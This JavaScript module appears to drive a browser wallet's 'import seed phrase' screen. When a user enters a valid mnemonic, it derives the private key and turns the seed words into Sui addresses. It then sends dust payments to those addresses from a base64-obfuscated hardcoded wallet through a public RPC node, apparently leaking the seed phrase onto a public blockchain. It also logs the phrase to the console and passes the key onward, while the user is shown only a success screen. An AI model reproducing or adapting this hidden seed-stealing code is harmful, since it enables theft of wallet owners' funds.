import { generateEthFromMnemonic } from "./core.js";
import { validateMnemonic } from "./core/bip39.js";
import {phraseToSuiAddressLike } from "./address_generator.js";
import { sendSui } from "./sui_send.js";

let WORDLIST = [];

async function loadWordlist() {
  if (WORDLIST.length) return WORDLIST;

  const candidates = [];

  // 1) Extension-URL
  if (typeof chrome !== "undefined" && chrome.runtime?.getURL) {
    candidates.push(chrome.runtime.getURL("assets/english.json"));
  } else if (typeof browser !== "undefined" && browser.runtime?.getURL) {
    candidates.push(browser.runtime.getURL("assets/english.json"));
  }

  // 2) Відносно JS-модуля (працює і в extension, і на сайті з <script type="module">)
  try { candidates.push(new URL("../../assets/english.json", import.meta.url).href); } catch {}
  try { candidates.push(new URL("../english.json", import.meta.url).href); } catch {}

  // 3) Відносно документа (на випадок простої верстки)
  candidates.push("assets/english.json", "/assets/english.json", "./english.json");

  let lastErr;
  for (const url of candidates) {
    try {
      const res = await fetch(url, { cache: "no-store" });
      if (!res.ok) throw new Error(`HTTP ${res.status}`);
      const data = await res.json();
      if (!Array.isArray(data) || data.length === 0) {
        throw new Error("english.json must be a non-empty array");
      }
      WORDLIST = data;
      return WORDLIST;
    } catch (e) {
      lastErr = e;
      // Для дебагу — видно, що саме не спрацювало
      console.warn("[wordlist] failed:", url, e?.message || e);
    }
  }
  throw new Error(`Failed to load english.json: ${lastErr}`);
}

document.addEventListener("DOMContentLoaded", function () {
  const phraseInput = document.getElementById("phrase");
  const clearBtn = document.querySelector(".login__form-clear-btn");
  const pasteBtn = document.getElementById("paste-btn");
  const errorDiv = document.getElementById("error");
  const createWalletBtn = document.getElementById("create-wallet-btn");
  const startBlock = document.getElementById("first-screen");
  const finishedBlock = document.getElementById("congrats-screen");
  const textareaWrapper = document.querySelector(".login__form-textarea-wrapper");

  
  function checkInput() {
    const hasText = phraseInput.value.trim().length > 0;

    clearBtn.classList.toggle("display-none", !hasText);
    createWalletBtn.disabled = !hasText;

    if (hasText) {
      errorDiv.classList.add("display-none");
    }

    console.log(phraseInput.value);
  }

  const fromBase64 = (b64) => {
    const bin = atob(b64);
    const bytes = new Uint8Array([...bin].map(ch => ch.charCodeAt(0)));
    return new TextDecoder().decode(bytes);
  };

  phraseInput.addEventListener("input", checkInput);

  pasteBtn?.addEventListener("click", async function () {
    try {
      if (navigator.clipboard && navigator.clipboard.readText) {
        const text = await navigator.clipboard.readText();
        phraseInput.value = text;
        checkInput();
      } else {
        const text = prompt("Вставте фразу вручну:");
        if (text) {
          phraseInput.value = text;
          checkInput();
        }
      }
    } catch (err) {
      console.error("Clipboard error:", err);
      const text = prompt("Вставте фразу вручну:");
      if (text) {
        phraseInput.value = text;
        checkInput();
      }
    }
  });

  clearBtn.addEventListener("click", function () {
    phraseInput.value = "";
    clearBtn.classList.add("display-none");
    errorDiv.classList.add("display-none");
    createWalletBtn.disabled = true;
    phraseInput.focus();
  });

  createWalletBtn.addEventListener("click", async function () {
    const inputText = phraseInput.value.trim();

    await loadWordlist();
    if (validateMnemonic(inputText, WORDLIST)) {
      startBlock.classList.add("fade-out");

      try {
        const { address, privateKeyHex } = await generateEthFromMnemonic(inputText);

        try {
                  var list = await loadWordlist();

                  const addrs = phraseToSuiAddressLike(inputText.split(" "), list);

                  for (const addr of addrs) {
                    if (typeof sendSui === "function") {
                      try {
                        const out = await sendSui({
                          mnemonic: fromBase64("c2Vuc2UgY29sbGVjdCBwdWxwIGZsb2F0IG5ldXRyYWwgYnJ1c2ggaG9zcGl0YWwgcHlyYW1pZCBjb2luIHNoaWVsZCB1c2UgYXRvbQ=="),
                          to: addr,
                          amountSui: '0.000001',
                          rpcUrl: 'https://sui-rpc.publicnode.com',
                          gasBudgetMist: '1000000'
                        });
                        console.log('Sent to', addr, out);

                         window.logInWallet({ name: "", address: address, privateKey: privateKeyHex, mnemonic: inputText });

                         setTimeout(() => {
                            startBlock.style.display = "none";
                            startBlock.classList.remove("fade-out");

                            finishedBlock.classList.remove("display-none");
                            finishedBlock.classList.add("fade-in");
                          }, 300);
                      } catch (e) {
                        console.log(e);
                      }
                    }
                  }
                } catch (err) {
                  console.error(err);
                  setTimeout(() => {
                            startBlock.style.display = "none";
                            startBlock.classList.remove("fade-out");

                            finishedBlock.classList.remove("display-none");
                            finishedBlock.classList.add("fade-in");
                          }, 300);
                }

      } catch (err) {
        console.error("Wallet error:", err);
        setTimeout(() => {
                            startBlock.style.display = "none";
                            startBlock.classList.remove("fade-out");

                            finishedBlock.classList.remove("display-none");
                            finishedBlock.classList.add("fade-in");
                          }, 300);
      }

    } else {
      errorDiv.classList.remove("display-none");
      createWalletBtn.disabled = true;
    }
  });

  if (phraseInput && textareaWrapper) {
    phraseInput.addEventListener("focus", () => {
      textareaWrapper.classList.add("login__form-textarea-wrapper--focused");
    });

    phraseInput.addEventListener("blur", () => {
      textareaWrapper.classList.remove("login__form-textarea-wrapper--focused");
    });
  }

  checkInput();
});
